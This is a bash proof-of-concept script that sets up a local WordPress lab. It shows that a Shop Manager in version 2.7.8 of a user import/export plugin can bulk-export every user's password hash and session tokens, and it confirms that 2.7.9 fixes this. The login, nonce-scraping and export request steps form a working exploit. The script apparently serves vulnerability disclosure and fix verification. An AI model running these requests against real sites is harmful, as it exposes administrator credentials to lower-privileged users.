#!/usr/bin/env bash
# Export and Import Users and Customers 2.7.8 — Shop Manager can export user_pass + session_tokens
# The WooCommerce default shop_manager role has list_users + import, so it can access
# wp-admin/users.php and the plugin's bulk "Export to CSV" action.
# Usage: ./poc-iew-shopmanager-export.sh
set -euo pipefail

BASE="$(cd "$(dirname "$0")" && pwd)"
VULN="$BASE/../src/users-customers-import-export-for-wp-woocommerce.2.7.8/users-customers-import-export-for-wp-woocommerce"
FIXED="$BASE/../src/users-customers-import-export-for-wp-woocommerce.2.7.9/users-customers-import-export-for-wp-woocommerce"
COMPOSE="$BASE/work-iew/docker-compose.yml"
PROJECT="${PROJECT:-iew-poc}"
PORT="${PORT:-7013}"
URL="http://127.0.0.1:$PORT"
ADMIN_PASS="${ADMIN_PASS:-AdminPass!2026}"
SHOP_PASS="${SHOP_PASS:-ShopPass!2026}"

dc() { docker compose -p "$PROJECT" -f "$COMPOSE" "$@"; }
wp_php() { dc exec -T wordpress php "$@"; }

login() {
    local user="$1" pass="$2" jar="$3"
    rm -f "$jar"
    curl -sS -c "$jar" -o /dev/null "$URL/wp-login.php"
    curl -sS -b "$jar" -c "$jar" -o /dev/null -X POST "$URL/wp-login.php" \
        --data-urlencode "log=$user" --data-urlencode "pwd=$pass" \
        --data "wp-submit=Log In&redirect_to=$URL/wp-admin/&testcookie=1"
}

echo "[*] Starting WordPress lab on $URL"
dc up -d >/dev/null
for _ in $(seq 1 60); do
    if curl -sf "$URL/wp-admin/install.php" >/dev/null 2>&1; then break; fi
    sleep 2
done
if ! curl -s "$URL/wp-admin/install.php" | grep -q 'Already Installed'; then
    echo "[*] Installing WordPress"
    curl -sS -o /dev/null -X POST "$URL/wp-admin/install.php?step=2" \
        --data-urlencode 'weblog_title=IEW PoC' \
        --data-urlencode 'user_name=admin' \
        --data-urlencode "admin_password=$ADMIN_PASS" \
        --data-urlencode "admin_password2=$ADMIN_PASS" \
        --data-urlencode 'admin_email=admin@lab.test' \
        --data 'blog_public=0' --data 'Submit=Install WordPress'
fi

echo "[*] Installing vulnerable plugin 2.7.8"
dc exec -T wordpress rm -rf /var/www/html/wp-content/plugins/users-customers-import-export-for-wp-woocommerce
dc cp "$VULN" wordpress:/var/www/html/wp-content/plugins/users-customers-import-export-for-wp-woocommerce >/dev/null
dc exec -T wordpress chown -R www-data:www-data /var/www/html/wp-content/plugins/users-customers-import-export-for-wp-woocommerce
dc restart wordpress >/dev/null
sleep 2

wp_php <<'PHP'
<?php
require '/var/www/html/wp-load.php';
require_once ABSPATH . 'wp-admin/includes/plugin.php';
activate_plugin('users-customers-import-export-for-wp-woocommerce/users-customers-import-export-for-wp-woocommerce.php');

// The WooCommerce default shop_manager role (see woocommerce/includes/class-wc-install.php)
// includes list_users and import. Use that capability set here.
$caps = array(
    'read' => true, 'list_users' => true, 'edit_users' => true, 'delete_users' => true,
    'create_users' => true, 'promote_users' => true, 'import' => true, 'export' => true,
    'upload_files' => true, 'edit_posts' => true, 'edit_pages' => true,
    'manage_categories' => true, 'manage_links' => true, 'moderate_comments' => true,
    'edit_theme_options' => true, 'level_0' => true, 'level_1' => true,
    'level_2' => true, 'level_3' => true, 'level_4' => true, 'level_5' => true,
    'level_6' => true, 'level_7' => true, 'level_8' => true, 'level_9' => true,
);
$role = get_role('shop_manager');
if (! $role) {
    add_role('shop_manager', 'Shop Manager', $caps);
} else {
    foreach ($caps as $cap => $grant) { $role->add_cap($cap, $grant); }
}
$uid = username_exists('shopmanager');
if (! $uid) { $uid = wp_create_user('shopmanager', 'ShopPass!2026', 'shop@lab.test'); }
$user = new WP_User($uid);
$user->set_role('shop_manager');
echo 'shopmanager id=' . $uid . ' role=' . implode(',', $user->roles) . "\n";
PHP

echo "[*] Logging in as admin (creates an admin session token) and shop manager"
login admin "$ADMIN_PASS" "$BASE/work-iew/admin.cookies"
login shopmanager "$SHOP_PASS" "$BASE/work-iew/shop.cookies"

# Consume the plugin's first-activation welcome redirect before fetching users.php.
curl -sS -L -b "$BASE/work-iew/shop.cookies" -o /dev/null "$URL/wp-admin/" || true

echo "[*] Fetching Users list as shop manager and extracting the bulk-users nonce"
curl -sS -L -b "$BASE/work-iew/shop.cookies" -o "$BASE/work-iew/users.html" "$URL/wp-admin/users.php"
if ! grep -q 'bulk-action-selector-top' "$BASE/work-iew/users.html"; then
    echo "[-] Did not land on the Users list. First admin request may have been redirected."; head -c 300 "$BASE/work-iew/users.html"; echo; exit 1
fi
NONCE=$(grep -o 'name="_wpnonce" value="[^"]*"' "$BASE/work-iew/users.html" | head -1 | sed 's/.*value="//;s/"//')
echo "    nonce=$NONCE"

bulk_export() {
    local out="$1"
    curl -sS -b "$BASE/work-iew/shop.cookies" -o "$out" -X POST "$URL/wp-admin/users.php" \
        --data-urlencode 'action=wt_ier_download_users' \
        --data-urlencode "_wpnonce=$NONCE" \
        --data-urlencode '_wp_http_referer=/wp-admin/users.php' \
        --data-urlencode 'users[]=1' \
        --data-urlencode 'users[]=3'
}

echo "[*] Triggering bulk Export to CSV as shop manager (vulnerable 2.7.8)"
bulk_export "$BASE/work-iew/bulk-export-278.csv"
if grep -q '"user_pass"' "$BASE/work-iew/bulk-export-278.csv" && grep -q '"session_tokens"' "$BASE/work-iew/bulk-export-278.csv"; then
    echo "[+] CSV header includes user_pass and session_tokens"
else
    echo "[-] Sensitive columns missing; export may have failed"
    head -c 600 "$BASE/work-iew/bulk-export-278.csv"; echo
    exit 1
fi
if grep -q '\$wp\$2y\$10\$' "$BASE/work-iew/bulk-export-278.csv"; then
    echo "[+] Admin password hash appears in the CSV"
else
    echo "[-] No WordPress password hash found in CSV"
    exit 1
fi

echo "[*] Swapping to 2.7.9 and repeating the same request"
dc exec -T wordpress rm -rf /var/www/html/wp-content/plugins/users-customers-import-export-for-wp-woocommerce
dc cp "$FIXED" wordpress:/var/www/html/wp-content/plugins/users-customers-import-export-for-wp-woocommerce >/dev/null
dc exec -T wordpress chown -R www-data:www-data /var/www/html/wp-content/plugins/users-customers-import-export-for-wp-woocommerce
# PHP opcache must not keep the 2.7.8 classes after the swap.
dc restart wordpress >/dev/null
sleep 2
bulk_export "$BASE/work-iew/bulk-export-279.csv"
if grep -q '"user_pass"\|"session_tokens"' "$BASE/work-iew/bulk-export-279.csv"; then
    echo "[-] 2.7.9 still exposes a sensitive column; investigate"
    exit 1
else
    echo "[+] 2.7.9 removed user_pass and session_tokens from the same export"
fi

echo "[+] CONFIRMED: shop_manager exported the administrator password hash (2.7.8); fixed in 2.7.9."
echo "    Evidence: $BASE/work-iew/bulk-export-278.csv and bulk-export-279.csv"
exit 0
